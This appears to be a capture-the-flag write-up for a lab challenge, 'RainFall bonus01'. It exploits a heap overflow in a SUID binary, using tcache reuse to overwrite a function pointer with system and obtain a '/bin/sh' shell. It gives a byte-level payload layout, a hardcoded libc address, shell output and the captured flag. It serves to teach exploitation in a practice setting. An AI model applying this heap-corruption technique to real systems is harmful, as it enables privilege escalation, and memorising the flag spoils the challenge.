# RainFall bonus01 — `zion` (heap overflow → function-pointer hijack)

- **Goal**: Exploit the SUID binary `/home/bonus01/zion` (SUID flagbonus01, uid 1028) to get a shell and read `/home/flagbonus01/.pass`.
- **Flag**: `8g8nnrrtsasgf9i7etv0s9a21j5f9riw`
- **Vulnerability**: heap overflow (`read(data, size+0x40)`) + an overwritable function-pointer call (`meta->on_free`).
- **Technique**: use tcache reuse to make `data` adjacent to another block's `meta`, overflow to overwrite `on_free` with `system`, and put `"/bin/sh"` in the argument.
- **Significance**: the series' first **heap** challenge. One function pointer, no ROP / libc leak.

---

## 1. Protections

| Protection | State | Impact |
| --- | --- | --- |
| Stack Canary | Enabled | stack untouched → irrelevant |
| NX | Enabled | no shellcode (and no ROP needed) |
| PIE | Enabled | fixed since ASLR is off |
| **Full RELRO** (BIND_NOW) | Enabled | **GOT not writable** → target a heap function pointer |
| ASLR | Disabled (`=0`) | PIE·libc fixed → `system` address fixed, no leak needed |

> Full RELRO makes the GOT read-only → classic GOT hijacking is blocked. Instead, a **function pointer stored on the heap** is the attack point.

---

## 2. Structure & Vulnerability

```c
struct meta {                 // malloc(0x20)
  int id; int size;           // +0x00, +0x04
  char label[16];             // +0x08  (strncpy 15B)
  void (*on_free)(void*);     // +0x18  = default_on_free
};

// alloc_block(size=0x40, label):
meta = malloc(0x20); data = malloc(0x40);
meta->on_free = default_on_free; strncpy(meta->label, label, 15);
read(0, data, size + 0x40);   // (1) 0x80 into a 0x40 buffer -> heap overflow
free(data);

// free_block(i):
meta->on_free(meta);          // (2) function-pointer call, arg rdi = meta (we control its contents)

// main: setreuid(euid,euid); alloc("ALPHA"); alloc("BETA"); free_block(0); free_block(1)
```

1. **Heap overflow**: `0x80` read into `data` (0x40) → overruns 0x40 bytes past it.
2. **Function-pointer call**: `free_block`'s `meta->on_free(meta)` → overwrite it to hijack RIP, with the arg being the `meta` we filled.

---

## 3. Core — tcache-reuse heap feng shui

The overflow is in `data`, but the target `on_free` is in **another block's `meta`**. tcache reuse makes them adjacent.

```
block0: allocate data0(=B0) -> free(data0) -> B0 goes to tcache[0x50]
block1: meta1 = malloc(0x20) -> top (right after the just-freed B0)
        data1 = malloc(0x40) -> reuses B0 from tcache[0x50]  => data1 == B0
result: [ data1(B0) ][ meta1 ]  <- adjacent!
```

Chunk math: `meta1 = B0 + 0x50`, `meta1->on_free = B0 + 0x68` → **input offset `0x68` overwrites `on_free`.**

### Heap diagram — overflow from `data1` into the adjacent `meta1`

tcache reuse puts the 0x40 `data1` buffer right before `meta1`, so the 0x80-byte
`read(0, data1, …)` runs straight through `data1` into `meta1`'s fields:

```
   offset  bytes                       lands on
   ──────  ──────────────────────────  ─────────────────────────────────────
   0x00    b"A"*0x48                    data1 body  (ignored)
   0x48    p64(0x31)                    meta1 chunk size   (keeps free() safe)
   0x50    b"/bin/sh\0"                 meta1[0]  →  system's arg (rdi = &meta1)
   0x58    b"B"*0x10                    meta1.label
   0x68    p64(system)                  meta1->on_free     ◄── hijack

   free_block(1)  ⇒  meta1->on_free(meta1)  =  system("/bin/sh")
```

> **Keep block0's input short (`init`, 4B).** block0's read can also overflow, but there `data0` is followed only by the top chunk; writing long **corrupts top** and breaks block1's `meta1` allocation (carved from top).

---

## 4. Exploit — `on_free=system`, arg=`"/bin/sh"`

`free_block(1)` = `meta1->on_free(meta1)` (rdi=meta1). So:
- `meta1->on_free = system`, and `meta1`'s first 8B = `"/bin/sh\0"` → `system("/bin/sh")`.
- `main` already called `setreuid` → a flagbonus01 shell.

**block1 payload (0x70):**
```
[0x00:0x48] "A"*0x48       # data1 working area (meaningless)
[0x48:0x50] p64(0x31)      # meta1 chunk size field (safe for free())
[0x50:0x58] "/bin/sh\0"    # meta1[0] = system's arg (rdi=&meta1)
[0x58:0x68] "B"*0x10       # meta1 label
[0x68:0x70] p64(system)    # meta1->on_free  <- hijack
```

- `read(2)` → no `0x00`/`0x0a` constraint (NUL/newline free). `system` is **hardcoded** `0x7ffff7c58750` (ASLR off), `/bin/sh` inlined in the payload.
- **Delivery (pwntools + SSH, single-shot)**: `recvrepeat` to wait on the block prompt, send `init` (block0) then the payload (block1); after the overflow, wait for the shell before `cat` — otherwise `read(0x80)` eats the command.

---

## 5. Attack chain & result

```
block0: short input -> free(data0) -> B0 in tcache[0x50]
block1: meta1(top, after B0) + data1(reuses B0)  => meta1 right after data1
        read(0x80) overflow: 0x50="/bin/sh\0"(rdi), 0x68=system(on_free)
free_block(1): system(meta1) = system("/bin/sh") -> shell
  -> cat /home/flagbonus01/.pass
```
```
uid=1028(flagbonus01) gid=1014(bonus01) ...
8g8nnrrtsasgf9i7etv0s9a21j5f9riw
```

---

## 6. Likely Q&A

- **Why a heap function pointer (not GOT)?** → Full RELRO makes the GOT read-only → target the heap callback `on_free`.
- **Role of tcache reuse?** → Heap feng shui to place the overflow site (`data1`) adjacent to the target (`meta1`).
- **Why one-shot?** → `on_free(meta)` lets us control the arg (`meta`) too → `system("/bin/sh")` directly.
- **Why keep block0 short?** → A long write corrupts the top chunk → breaks `meta1` allocation.

## References
- glibc tcache: https://sourceware.org/glibc/wiki/MallocInternals
- how2heap: https://github.com/shellphish/how2heap
- Full RELRO: https://www.redhat.com/en/blog/hardening-elf-binaries-using-relocation-read-only-relro

> **Fact-check**: `system` address, offset (0x68), flagbonus01 uid (1028) — measured on this machine (ASLR off, glibc 2.39).
